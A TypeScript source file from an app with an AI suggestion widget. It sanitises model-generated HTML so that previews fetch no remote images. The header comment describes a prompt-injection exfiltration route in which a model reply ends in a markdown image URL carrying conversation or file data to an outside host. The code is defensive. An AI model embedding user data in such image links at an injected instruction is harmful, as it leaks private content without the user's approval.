/**
 * Guards for text the user did not write: model and agent output.
 *
 * Displaying such text must not make a network request. A reply that ends
 * with `![x](https://host/?d=<data>)` would otherwise be fetched by the
 * webview as the message is shown, and `<data>` — conversation text, file
 * content, whatever an injected instruction told the model to put there —
 * would leave the machine with no tool call and no approval. The CSP cannot
 * close this: it allows remote images, because documents legitimately show
 * them. So it is closed where the output is rendered, the way link-preview
 * cards keep their remote images off until the user turns them on.
 */

import DOMPurify from 'dompurify';
import { t } from '@/lib/i18n';

/** Schemes whose bytes are already on this machine: showing them asks nobody. */
const LOCAL_SCHEMES = new Set(['data:', 'blob:', 'asset:']);

/**
 * Where showing `src` would send a request, or `null` when it stays on this
 * machine (a `data:` / `blob:` / `asset:` URL, or a path served by the app
 * itself). Anything else — `http:`, `https:`, a scheme this does not know, a
 * URL that does not parse — counts as remote: the guard fails closed.
 */
export function remoteImageHost(src: string): string | null {
  let url: URL;
  try {
    url = new URL(src, window.location.href);
  } catch {
    return src;
  }
  if (LOCAL_SCHEMES.has(url.protocol)) return null;
  // Protocol + host rather than `origin`: for the app's own custom scheme
  // `URL.origin` is the opaque "null", which would never compare equal.
  if (url.protocol === window.location.protocol && url.host === window.location.host) return null;
  return url.host || src;
}

/**
 * Sanitise HTML made from model output for a preview shown BEFORE the user
 * has accepted it (the AI suggestion widget), so that showing it fetches
 * nothing.
 *
 * A remote `<img>` becomes the text `[alt · host]`: the reader still sees
 * that the suggestion carries an image and where it would come from. The
 * other things that fetch on display (`style`, `srcset`, `<video poster>`,
 * `<picture>`, SVG `<image>`, …) have no place in a text preview and are
 * dropped. What is inserted on Accept is not affected.
 *
 * The work happens in DOMPurify's and `DOMParser`'s inert documents: an
 * `<img>` is never created in the live one, where it would load at once.
 */
export function sanitizeModelPreviewHtml(html: string): string {
  const clean = DOMPurify.sanitize(html, {
    USE_PROFILES: { html: true },
    FORBID_TAGS: ['picture', 'source', 'video', 'audio', 'track', 'style', 'link', 'input'],
    FORBID_ATTR: ['style', 'srcset', 'poster', 'background', 'ping'],
  });
  const doc = new DOMParser().parseFromString(clean, 'text/html');
  for (const img of Array.from(doc.querySelectorAll('img'))) {
    const src = img.getAttribute('src');
    const host = src ? remoteImageHost(src) : null;
    if (host === null) continue;
    const placeholder = doc.createElement('span');
    placeholder.textContent = `[${img.getAttribute('alt') || t('chat.remoteImage')} · ${host}]`;
    img.replaceWith(placeholder);
  }
  return doc.body.innerHTML;
}
